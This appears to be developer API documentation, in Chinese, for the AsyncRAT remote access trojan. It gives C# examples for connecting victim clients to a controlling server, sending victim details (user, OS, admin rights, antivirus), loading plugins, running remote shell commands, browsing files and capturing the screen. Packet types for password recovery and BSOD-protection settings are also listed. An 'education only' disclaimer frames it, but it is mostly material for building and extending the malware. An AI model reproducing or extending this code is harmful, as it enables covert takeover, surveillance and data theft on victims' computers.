# AsyncRAT API 文档

## 概述

AsyncRAT 是一个远程访问工具（RAT），通过安全加密连接远程监控和控制其他计算机。本文档详细介绍了 AsyncRAT 的公共 API、函数和组件。

## 目录

1. [核心架构](#核心架构)
2. [加密算法 API](#加密算法-api)
3. [网络连接 API](#网络连接-api)
4. [消息包处理 API](#消息包处理-api)
5. [插件系统 API](#插件系统-api)
6. [辅助工具 API](#辅助工具-api)
7. [设置配置 API](#设置配置-api)
8. [使用示例](#使用示例)

---

## 核心架构

AsyncRAT 采用客户端-服务器架构，主要包含以下组件：

- **Server**: 服务端控制中心，管理客户端连接
- **Client**: 客户端代理，执行远程命令
- **Plugin**: 插件系统，扩展功能模块
- **MessagePack**: 消息序列化库

---

## 加密算法 API

### Aes256 类

AES-256 加密算法实现，支持 HMAC 认证的安全加密。

#### 构造函数

```csharp
public Aes256(string masterKey)
```

**参数:**
- `masterKey` (string): 主密钥，用于生成加密和认证密钥

**异常:**
- `ArgumentException`: 当 masterKey 为 null 或空时抛出

**示例:**
```csharp
// 创建 AES-256 加密实例
Aes256 aes = new Aes256("MySecretKey123");
```

#### 加密方法

```csharp
public string Encrypt(string input)
public byte[] Encrypt(byte[] input)
```

**参数:**
- `input` (string/byte[]): 要加密的数据

**返回值:**
- string 版本返回 Base64 编码的加密数据
- byte[] 版本返回原始加密字节数组

**格式说明:**
```
| HMAC (32字节) | IV (16字节) | 密文 |
```

**示例:**
```csharp
Aes256 aes = new Aes256("MySecretKey123");

// 加密字符串
string encrypted = aes.Encrypt("Hello World");
Console.WriteLine($"加密结果: {encrypted}");

// 加密字节数组
byte[] data = Encoding.UTF8.GetBytes("Hello World");
byte[] encryptedBytes = aes.Encrypt(data);
```

#### 解密方法

```csharp
public string Decrypt(string input)
public byte[] Decrypt(byte[] input)
```

**参数:**
- `input` (string/byte[]): 要解密的数据

**返回值:**
- 解密后的原始数据

**异常:**
- `ArgumentNullException`: 输入为 null 时抛出
- `CryptographicException`: HMAC 验证失败时抛出

**示例:**
```csharp
Aes256 aes = new Aes256("MySecretKey123");

// 解密字符串
string decrypted = aes.Decrypt(encryptedString);
Console.WriteLine($"解密结果: {decrypted}");

// 解密字节数组
byte[] decryptedBytes = aes.Decrypt(encryptedBytes);
string result = Encoding.UTF8.GetString(decryptedBytes);
```

### Sha256 类

SHA-256 哈希算法实现。

```csharp
public static class Sha256
{
    public static byte[] ComputeHash(byte[] input)
}
```

**参数:**
- `input` (byte[]): 要计算哈希的数据

**返回值:**
- SHA-256 哈希值（32字节）

**示例:**
```csharp
byte[] data = Encoding.UTF8.GetBytes("Hello World");
byte[] hash = Sha256.ComputeHash(data);
string hashString = Convert.ToBase64String(hash);
```

---

## 网络连接 API

### ClientSocket 类

客户端网络连接管理类，处理与服务器的 SSL 连接。

#### 主要属性

```csharp
public static Socket TcpClient { get; set; }      // 主要 Socket 连接
public static SslStream SslClient { get; set; }  // SSL 流
public static bool IsConnected { get; set; }     // 连接状态
public static int Interval { get; set; }         // Ping 间隔
```

#### 初始化连接

```csharp
public static void InitializeClient()
```

**功能:**
- 创建 TCP Socket 连接
- 建立 SSL 安全连接
- 支持域名解析和多服务器连接
- 支持 Pastebin 动态配置

**示例:**
```csharp
// 初始化客户端连接
ClientSocket.InitializeClient();

// 检查连接状态
if (ClientSocket.IsConnected)
{
    Console.WriteLine("连接成功");
}
```

#### 发送数据

```csharp
public static void Send(byte[] msg)
```

**参数:**
- `msg` (byte[]): 要发送的消息数据

**功能:**
- 线程安全的数据发送
- 自动处理大文件分块传输（>1MB）
- 包含消息长度头

**示例:**
```csharp
// 创建消息包
MsgPack msgpack = new MsgPack();
msgpack.ForcePathObject("Packet").AsString = "Ping";
msgpack.ForcePathObject("Message").AsString = "Hello Server";

// 发送消息
ClientSocket.Send(msgpack.Encode2Bytes());
```

#### 重连机制

```csharp
public static void Reconnect()
```

**功能:**
- 清理现有连接资源
- 重置连接状态
- 准备重新连接

**示例:**
```csharp
// 检查连接并重连
if (!ClientSocket.IsConnected)
{
    ClientSocket.Reconnect();
    ClientSocket.InitializeClient();
}
```

### Clients 类（服务端）

服务端客户端连接管理类。

```csharp
public class Clients
{
    public Socket TcpClient { get; set; }
    public SslStream SslClient { get; set; }
    public string ID { get; set; }
    public string Ip { get; set; }
    public ListViewItem LV { get; set; }
    
    public void Send(object msg)
    public void SendPlugin(string hash)
}
```

**示例:**
```csharp
// 向特定客户端发送消息
MsgPack packet = new MsgPack();
packet.ForcePathObject("Packet").AsString = "command";
packet.ForcePathObject("Data").AsString = "execute";

client.Send(packet.Encode2Bytes());
```

---

## 消息包处理 API

### MsgPack 类

MessagePack 序列化和反序列化实现。

#### 创建消息包

```csharp
public class MsgPack : IEnumerable
{
    public MsgPack ForcePathObject(string path)
    public void Add(string key, string value)
    public void Add(string key, int value)
}
```

**示例:**
```csharp
// 创建新的消息包
MsgPack msgpack = new MsgPack();

// 设置字符串值
msgpack.ForcePathObject("Packet").AsString = "ClientInfo";
msgpack.ForcePathObject("Username").AsString = Environment.UserName;
msgpack.ForcePathObject("ComputerName").AsString = Environment.MachineName;

// 设置数值
msgpack.ForcePathObject("ProcessCount").AsInteger = Process.GetProcesses().Length;
```

#### 数据类型支持

```csharp
// 字符串类型
public string AsString { get; set; }

// 整数类型
public Int64 AsInteger { get; set; }

// 浮点数类型
public Double AsFloat { get; set; }

// 数组类型
public MsgPackArray AsArray { get; }

// 二进制数据
public void SetAsBytes(byte[] value)
public byte[] GetAsBytes()
```

**示例:**
```csharp
MsgPack msgpack = new MsgPack();

// 不同数据类型的设置
msgpack.ForcePathObject("Name").AsString = "AsyncRAT";
msgpack.ForcePathObject("Version").AsFloat = 0.58;
msgpack.ForcePathObject("Port").AsInteger = 6606;

// 设置二进制数据
byte[] imageData = File.ReadAllBytes("screenshot.jpg");
msgpack.ForcePathObject("Image").SetAsBytes(imageData);

// 创建数组
MsgPack arrayPack = msgpack.ForcePathObject("ProcessList");
arrayPack.AsArray.Add("notepad.exe");
arrayPack.AsArray.Add("chrome.exe");
```

#### 序列化和反序列化

```csharp
public byte[] Encode2Bytes()
public void DecodeFromBytes(byte[] bytes)
public void DecodeFromStream(Stream ms)
```

**示例:**
```csharp
// 序列化为字节数组
MsgPack msgpack = new MsgPack();
msgpack.ForcePathObject("Test").AsString = "Hello";
byte[] serialized = msgpack.Encode2Bytes();

// 从字节数组反序列化
MsgPack received = new MsgPack();
received.DecodeFromBytes(serialized);
string value = received.ForcePathObject("Test").AsString; // "Hello"
```

### Packet 处理类

#### 服务端包处理

```csharp
public class Packet
{
    public Clients client;
    public byte[] data;
    
    public void Read(object o)
}
```

**支持的包类型:**
- `ClientInfo`: 客户端信息
- `Ping`/`pong`: 心跳检测
- `Logs`: 日志消息
- `thumbnails`: 缩略图
- `recoveryPassword`: 密码恢复
- `remoteDesktop`: 远程桌面
- `fileManager`: 文件管理
- `shell`: 命令行
- `chat`: 聊天功能

**示例:**
```csharp
// 服务端处理客户端消息
Packet packet = new Packet();
packet.client = clientConnection;
packet.data = receivedData;
packet.Read(null);
```

#### 客户端包处理

```csharp
public static class Packet
{
    public static void Read(object data)
    public static void Error(string ex)
}
```

**支持的包类型:**
- `pong`: 响应服务端 ping
- `plugin`: 运行插件
- `savePlugin`: 保存插件

**示例:**
```csharp
// 客户端处理服务端消息
Packet.Read(receivedBytes);

// 发送错误信息
Packet.Error("连接失败");
```

---

## 插件系统 API

### Plugin 基类

所有插件必须实现的基础接口。

```csharp
public class Plugin
{
    public static Socket Socket;
    public static Mutex AppMutex;
    public static string Mutex;
    public static string BDOS;
    public static string Install;
    
    public void Run(Socket socket, X509Certificate2 certificate, string hwid, 
                   byte[] msgPack, Mutex mutex, string mtx, string bdos, string install)
}
```

**参数说明:**
- `socket`: 网络连接套接字
- `certificate`: SSL 证书
- `hwid`: 硬件 ID
- `msgPack`: 消息包数据
- `mutex`: 互斥锁
- `mtx`: 互斥锁名称
- `bdos`: BSOD 保护设置
- `install`: 安装设置

### 插件开发示例

```csharp
namespace Plugin
{
    public class MyPlugin
    {
        public void Run(Socket socket, X509Certificate2 certificate, string hwid, 
                       byte[] msgPack, Mutex mutex, string mtx, string bdos, string install)
        {
            // 初始化插件
            Plugin.Socket = socket;
            Plugin.AppMutex = mutex;
            
            // 解析消息包
            MsgPack unpack = new MsgPack();
            unpack.DecodeFromBytes(msgPack);
            
            // 执行插件逻辑
            string command = unpack.ForcePathObject("Command").AsString;
            switch (command)
            {
                case "GetSystemInfo":
                    GetSystemInfo();
                    break;
                case "ExecuteCommand":
                    ExecuteCommand(unpack.ForcePathObject("Cmd").AsString);
                    break;
            }
        }
        
        private void GetSystemInfo()
        {
            MsgPack response = new MsgPack();
            response.ForcePathObject("Packet").AsString = "SystemInfo";
            response.ForcePathObject("OS").AsString = Environment.OSVersion.ToString();
            response.ForcePathObject("User").AsString = Environment.UserName;
            
            // 发送响应
            Connection.Send(response.Encode2Bytes());
        }
    }
}
```

### 内置插件

#### FileManager 插件

文件管理功能插件。

**主要功能:**
- 文件浏览
- 文件上传/下载
- 文件删除/重命名
- 目录操作

**使用示例:**
```csharp
// 获取文件列表
MsgPack request = new MsgPack();
request.ForcePathObject("Packet").AsString = "fileManager";
request.ForcePathObject("Command").AsString = "getFiles";
request.ForcePathObject("Path").AsString = @"C:\";

ClientSocket.Send(request.Encode2Bytes());
```

#### RemoteDesktop 插件

远程桌面功能插件。

**主要功能:**
- 屏幕截图
- 远程控制
- 鼠标键盘事件

**使用示例:**
```csharp
// 请求屏幕截图
MsgPack request = new MsgPack();
request.ForcePathObject("Packet").AsString = "remoteDesktop";
request.ForcePathObject("Command").AsString = "capture";
request.ForcePathObject("Quality").AsInteger = 75;

ClientSocket.Send(request.Encode2Bytes());
```

---

## 辅助工具 API

### Methods 工具类

提供各种系统辅助功能。

```csharp
public static class Methods
{
    public static bool IsAdmin()
    public static void ClientOnExit()
    public static string Antivirus()
    public static void PreventSleep()
    public static string GetActiveWindowTitle()
}
```

#### 管理员权限检查

```csharp
public static bool IsAdmin()
```

**返回值:**
- `true`: 当前进程具有管理员权限
- `false`: 当前进程为普通用户权限

**示例:**
```csharp
if (Methods.IsAdmin())
{
    Console.WriteLine("当前运行在管理员权限下");
    // 执行需要管理员权限的操作
}
else
{
    Console.WriteLine("当前运行在普通用户权限下");
}
```

#### 获取杀毒软件信息

```csharp
public static string Antivirus()
```

**返回值:**
- 系统中安装的杀毒软件名称列表
- 如果未检测到杀毒软件，返回 "N/A"

**示例:**
```csharp
string antivirusInfo = Methods.Antivirus();
Console.WriteLine($"检测到的杀毒软件: {antivirusInfo}");
// 输出: "检测到的杀毒软件: Windows Defender, Kaspersky Internet Security"
```

#### 防止系统休眠

```csharp
public static void PreventSleep()
```

**功能:**
- 阻止系统进入睡眠模式
- 保持显示器常亮
- 确保程序持续运行

**示例:**
```csharp
// 在程序启动时调用
Methods.PreventSleep();
Console.WriteLine("已设置防止系统休眠");
```

#### 获取活动窗口标题

```csharp
public static string GetActiveWindowTitle()
```

**返回值:**
- 当前活动窗口的标题文本
- 如果获取失败，返回空字符串

**示例:**
```csharp
string windowTitle = Methods.GetActiveWindowTitle();
if (!string.IsNullOrEmpty(windowTitle))
{
    Console.WriteLine($"当前活动窗口: {windowTitle}");
}
```

### HwidGen 硬件ID生成器

```csharp
public static class HwidGen
{
    public static string HWID()
}
```

**功能:**
- 生成唯一的硬件标识符
- 基于系统硬件信息
- 用于客户端识别

**示例:**
```csharp
string hardwareId = HwidGen.HWID();
Console.WriteLine($"硬件ID: {hardwareId}");
```

### MutexControl 互斥锁控制

```csharp
public static class MutexControl
{
    public static Mutex currentApp;
    public static bool CreateMutex()
    public static void CloseMutex()
}
```

**功能:**
- 防止程序重复运行
- 管理进程互斥锁

**示例:**
```csharp
// 检查是否已有实例运行
if (!MutexControl.CreateMutex())
{
    Console.WriteLine("程序已在运行中");
    Environment.Exit(0);
}

// 程序退出时释放互斥锁
MutexControl.CloseMutex();
```

---

## 设置配置 API

### Settings 配置类

#### 服务端设置

```csharp
public static class Settings
{
    public static List<string> Blocked { get; }
    public static long SentValue { get; set; }
    public static long ReceivedValue { get; set; }
    public static string CertificatePath { get; }
    public static X509Certificate2 ServerCertificate { get; set; }
    public static string Version { get; }
    public static bool ReportWindow { get; set; }
}
```

**示例:**
```csharp
// 获取版本信息
Console.WriteLine($"AsyncRAT 版本: {Settings.Version}");

// 检查客户端是否被阻止
string clientIP = "192.168.1.100";
if (Settings.Blocked.Contains(clientIP))
{
    Console.WriteLine($"客户端 {clientIP} 已被阻止");
}

// 获取传输统计
Console.WriteLine($"已发送: {Settings.SentValue} 字节");
Console.WriteLine($"已接收: {Settings.ReceivedValue} 字节");
```

#### 客户端设置

```csharp
public static class Settings
{
    public static string Ports { get; }
    public static string Hosts { get; }
    public static string Version { get; }
    public static string Install { get; }
    public static string Key { get; }
    public static Aes256 aes256 { get; }
    public static string Hwid { get; }
    
    public static bool InitializeSettings()
}
```

**示例:**
```csharp
// 初始化客户端设置
if (Settings.InitializeSettings())
{
    Console.WriteLine("设置初始化成功");
    Console.WriteLine($"服务器地址: {Settings.Hosts}");
    Console.WriteLine($"服务器端口: {Settings.Ports}");
    Console.WriteLine($"硬件ID: {Settings.Hwid}");
}
else
{
    Console.WriteLine("设置初始化失败");
    Environment.Exit(0);
}
```

---

## 使用示例

### 完整的客户端连接示例

```csharp
using System;
using System.Threading;
using Client.Connection;
using Client.Helper;
using MessagePackLib.MessagePack;

class Program
{
    static void Main()
    {
        try
        {
            // 1. 初始化设置
            if (!Settings.InitializeSettings())
            {
                Console.WriteLine("设置初始化失败");
                return;
            }

            // 2. 检查互斥锁
            if (!MutexControl.CreateMutex())
            {
                Console.WriteLine("程序已在运行");
                return;
            }

            // 3. 防止系统休眠
            Methods.PreventSleep();

            // 4. 连接服务器
            while (true)
            {
                try
                {
                    if (!ClientSocket.IsConnected)
                    {
                        Console.WriteLine("正在连接服务器...");
                        ClientSocket.Reconnect();
                        ClientSocket.InitializeClient();
                        
                        if (ClientSocket.IsConnected)
                        {
                            Console.WriteLine("连接成功");
                            
                            // 发送客户端信息
                            SendClientInfo();
                        }
                    }
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"连接错误: {ex.Message}");
                }
                
                Thread.Sleep(5000);
            }
        }
        finally
        {
            // 清理资源
            Methods.ClientOnExit();
        }
    }

    static void SendClientInfo()
    {
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Packet").AsString = "ClientInfo";
        msgpack.ForcePathObject("HWID").AsString = Settings.Hwid;
        msgpack.ForcePathObject("User").AsString = Environment.UserName;
        msgpack.ForcePathObject("OS").AsString = Environment.OSVersion.ToString();
        msgpack.ForcePathObject("Camera").AsString = "Unknown";
        msgpack.ForcePathObject("Version").AsString = Settings.Version;
        msgpack.ForcePathObject("Admin").AsString = Methods.IsAdmin().ToString();
        msgpack.ForcePathObject("Antivirus").AsString = Methods.Antivirus();
        msgpack.ForcePathObject("Group").AsString = Settings.Group;

        ClientSocket.Send(msgpack.Encode2Bytes());
    }
}
```

### 服务端消息处理示例

```csharp
using System;
using Server.Handle_Packet;
using Server.Connection;
using MessagePackLib.MessagePack;

public class CustomPacketHandler
{
    public void HandleCustomCommand(Clients client, MsgPack msgpack)
    {
        string command = msgpack.ForcePathObject("Command").AsString;
        
        switch (command)
        {
            case "GetSystemInfo":
                RequestSystemInfo(client);
                break;
                
            case "ExecuteCommand":
                string cmd = msgpack.ForcePathObject("Cmd").AsString;
                ExecuteRemoteCommand(client, cmd);
                break;
                
            case "DownloadFile":
                string filePath = msgpack.ForcePathObject("Path").AsString;
                RequestFileDownload(client, filePath);
                break;
        }
    }

    private void RequestSystemInfo(Clients client)
    {
        MsgPack request = new MsgPack();
        request.ForcePathObject("Packet").AsString = "plugin";
        request.ForcePathObject("Dll").AsString = "SystemInfo";
        
        MsgPack msgpack = new MsgPack();
        msgpack.ForcePathObject("Command").AsString = "GetSystemInfo";
        
        request.ForcePathObject("Msgpack").SetAsBytes(msgpack.Encode2Bytes());
        
        client.Send(request.Encode2Bytes());
    }

    private void ExecuteRemoteCommand(Clients client, string command)
    {
        MsgPack request = new MsgPack();
        request.ForcePathObject("Packet").AsString = "shell";
        request.ForcePathObject("Command").AsString = command;
        
        client.Send(request.Encode2Bytes());
    }
}
```

### 自定义插件开发示例

```csharp
using System;
using System.Net.Sockets;
using System.Security.Cryptography.X509Certificates;
using System.Threading;
using MessagePackLib.MessagePack;

namespace Plugin
{
    public class SystemMonitor
    {
        public void Run(Socket socket, X509Certificate2 certificate, string hwid, 
                       byte[] msgPack, Mutex mutex, string mtx, string bdos, string install)
        {
            // 初始化插件环境
            Plugin.Socket = socket;
            Plugin.AppMutex = mutex;
            
            try
            {
                // 解析命令
                MsgPack unpack = new MsgPack();
                unpack.DecodeFromBytes(msgPack);
                
                string action = unpack.ForcePathObject("Action").AsString;
                
                switch (action)
                {
                    case "StartMonitoring":
                        StartSystemMonitoring();
                        break;
                        
                    case "GetProcessList":
                        GetRunningProcesses();
                        break;
                        
                    case "GetSystemResources":
                        GetSystemResourceUsage();
                        break;
                }
            }
            catch (Exception ex)
            {
                SendError($"插件执行错误: {ex.Message}");
            }
        }

        private void StartSystemMonitoring()
        {
            // 启动系统监控线程
            Thread monitorThread = new Thread(() =>
            {
                while (Connection.IsConnected)
                {
                    try
                    {
                        // 收集系统信息
                        var systemInfo = CollectSystemInfo();
                        
                        // 发送监控数据
                        MsgPack response = new MsgPack();
                        response.ForcePathObject("Packet").AsString = "SystemMonitor";
                        response.ForcePathObject("Type").AsString = "MonitorData";
                        response.ForcePathObject("Data").AsString = systemInfo;
                        response.ForcePathObject("Timestamp").AsString = DateTime.Now.ToString();
                        
                        Connection.Send(response.Encode2Bytes());
                        
                        Thread.Sleep(30000); // 每30秒发送一次
                    }
                    catch (Exception ex)
                    {
                        SendError($"监控错误: {ex.Message}");
                        break;
                    }
                }
            });
            
            monitorThread.IsBackground = true;
            monitorThread.Start();
            
            SendSuccess("系统监控已启动");
        }

        private string CollectSystemInfo()
        {
            // 收集CPU、内存、磁盘使用率等信息
            var info = new
            {
                CPU = GetCpuUsage(),
                Memory = GetMemoryUsage(),
                Disk = GetDiskUsage(),
                Network = GetNetworkUsage()
            };
            
            return Newtonsoft.Json.JsonConvert.SerializeObject(info);
        }

        private void SendSuccess(string message)
        {
            MsgPack response = new MsgPack();
            response.ForcePathObject("Packet").AsString = "SystemMonitor";
            response.ForcePathObject("Type").AsString = "Success";
            response.ForcePathObject("Message").AsString = message;
            
            Connection.Send(response.Encode2Bytes());
        }

        private void SendError(string error)
        {
            MsgPack response = new MsgPack();
            response.ForcePathObject("Packet").AsString = "SystemMonitor";
            response.ForcePathObject("Type").AsString = "Error";
            response.ForcePathObject("Message").AsString = error;
            
            Connection.Send(response.Encode2Bytes());
        }
    }
}
```

---

## 安全注意事项

### 1. 加密和认证

- 所有网络通信使用 AES-256 加密
- 使用 HMAC-SHA256 进行消息认证
- SSL/TLS 证书验证确保连接安全

### 2. 权限管理

- 检查管理员权限后执行敏感操作
- 使用互斥锁防止重复运行
- 插件沙箱化执行

### 3. 错误处理

- 完善的异常捕获和处理
- 安全的错误信息传输
- 连接断开时的资源清理

### 4. 合规使用

**重要声明**: AsyncRAT 仅用于教育目的。使用者必须确保：

- 仅在自己拥有或有明确授权的系统上使用
- 遵守当地法律法规
- 不用于恶意目的
- 承担使用后果的完全责任

---

## 版本信息

- **当前版本**: AsyncRAT 0.5.8
- **支持框架**: .NET Framework 4.0+ (客户端), .NET Framework 4.6+ (服务端)
- **开发环境**: Visual Studio 2019+

---

## 许可证

本项目基于 MIT 许可证开源。详见 [LICENSE](LICENSE) 文件。

---

*本文档最后更新时间: 2025-10-17*